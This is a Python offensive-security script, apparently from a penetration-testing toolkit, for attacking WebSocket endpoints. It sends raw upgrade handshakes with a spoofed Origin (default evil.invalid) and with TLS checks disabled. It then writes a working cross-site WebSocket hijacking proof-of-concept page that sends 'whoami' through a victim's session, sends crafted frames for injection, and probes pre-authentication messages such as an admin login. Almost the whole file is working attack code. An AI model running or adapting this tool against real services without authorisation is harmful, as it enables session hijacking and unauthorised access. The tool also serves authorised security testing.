#!/usr/bin/env python3
"""offensive-websocket-security - handshake, CSWSH and frame crafts.

Checks whether the upgrade honours an arbitrary Origin (cross-site WebSocket
hijacking), emits a working CSWSH PoC page, and can send raw masked frames so
injection and auth-bypass cases can be proven by hand.
"""
import argparse
import base64
import os
import socket
import ssl
import struct
import sys
import time

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log


def handshake(host, port, path, origin, tls, timeout, cookie=""):
    s = socket.create_connection((host, port), timeout=timeout)
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=host)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUpgrade: websocket\r\n"
           f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
           f"Sec-WebSocket-Version: 13\r\nOrigin: {origin}\r\n")
    if cookie:
        req += f"Cookie: {cookie}\r\n"
    req += "\r\n"
    s.sendall(req.encode())
    s.settimeout(timeout)
    data = b""
    try:
        while b"\r\n\r\n" not in data:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except Exception:
        pass
    head = data.split(b"\r\n\r\n")[0].decode("latin-1", "ignore")
    return s, head


def frame(payload, opcode=1, mask=True):
    data = payload.encode() if isinstance(payload, str) else payload
    b = bytes([0x80 | opcode])
    ln = len(data)
    if ln < 126:
        b += bytes([0x80 | ln if mask else ln])
    elif ln < 65536:
        b += bytes([0x80 | 126 if mask else 126]) + struct.pack("!H", ln)
    else:
        b += bytes([0x80 | 127 if mask else 127]) + struct.pack("!Q", ln)
    if mask:
        key = os.urandom(4)
        b += key + bytes(c ^ key[i % 4] for i, c in enumerate(data))
    else:
        b += data
    return b


def read_frame(s, timeout):
    s.settimeout(timeout)
    try:
        head = s.recv(2)
        if len(head) < 2:
            return b""
        ln = head[1] & 0x7F
        if ln == 126:
            ln = struct.unpack("!H", s.recv(2))[0]
        elif ln == 127:
            ln = struct.unpack("!Q", s.recv(8))[0]
        payload = b""
        while len(payload) < ln:
            chunk = s.recv(ln - len(payload))
            if not chunk:
                break
            payload += chunk
        return payload
    except Exception:
        return b""


POC = """<!doctype html><html><body><pre id="o"></pre>
<script>
var ws = new WebSocket("{url}");
ws.onopen = function(){ ws.send("whoami"); };
ws.onmessage = function(e){ document.getElementById('o').textContent += e.data + "\\n"; };
</script></body></html>
"""


def run(a):
    log.banner("websocket")
    url = a.url
    if not url.startswith("ws") and not url.startswith("http"):
        url = "ws://" + url
    tls = url.startswith("wss") or url.startswith("https")
    hostport = url.split("//")[1].split("/")[0]
    host = hostport.split(":")[0]
    port = int(hostport.split(":")[1]) if ":" in hostport else (443 if tls else 80)
    path = "/" + "/".join(url.split("//")[1].split("/")[1:]) if "/" in url.split("//")[1] else "/"

    log.info(f"handshake {host}:{port}{path}")
    s, head = handshake(host, port, path, a.origin, tls, a.timeout, a.cookie)
    first = head.split("\r\n", 1)[0]
    log.ok(f"status: {first}")
    if "101" not in first:
        log.warn("upgrade ditolak; cek path/header")
        s.close()
        return 1

    accepted = "101" in first
    if accepted and a.origin.split("://")[-1] not in host:
        log.ok(f"Origin {a.origin} diterima -> CSWSH mungkin (uji dengan korban login)")

    if a.poc:
        poc = POC.replace("{url}", url)
        open(a.poc, "w").write(poc)
        log.ok(f"PoC -> {a.poc}")

    if a.send:
        log.info(f"kirim frame: {a.send[:60]}")
        s.sendall(frame(a.send, opcode=1))
        resp = read_frame(s, a.timeout)
        log.ok(f"respons {len(resp)}b: {resp[:200]!r}")

    if a.auth_bypass:
        log.info("uji frame sebelum autentikasi")
        for msg in ("auth", "login", '{"action":"login","user":"admin"}', "admin"):
            s2, h2 = handshake(host, port, path, a.origin, tls, a.timeout, a.cookie)
            s2.sendall(frame(msg))
            r = read_frame(s2, a.timeout)
            log.ok(f"{msg[:30]:<32} -> {r[:80]!r}")
            s2.close()

    s.close()
    if a.evidence:
        log.evidence(a.evidence, "websocket.jsonl",
                     {"url": url, "status": first, "origin": a.origin})
    return 0


def add_args(p):
    p.add_argument("--url", required=True)
    p.add_argument("--origin", default="https://evil.invalid")
    p.add_argument("--cookie", default="")
    p.add_argument("--send", default="")
    p.add_argument("--poc", default="")
    p.add_argument("--auth-bypass", action="store_true")
    p.add_argument("--timeout", type=float, default=8)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_websocket", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
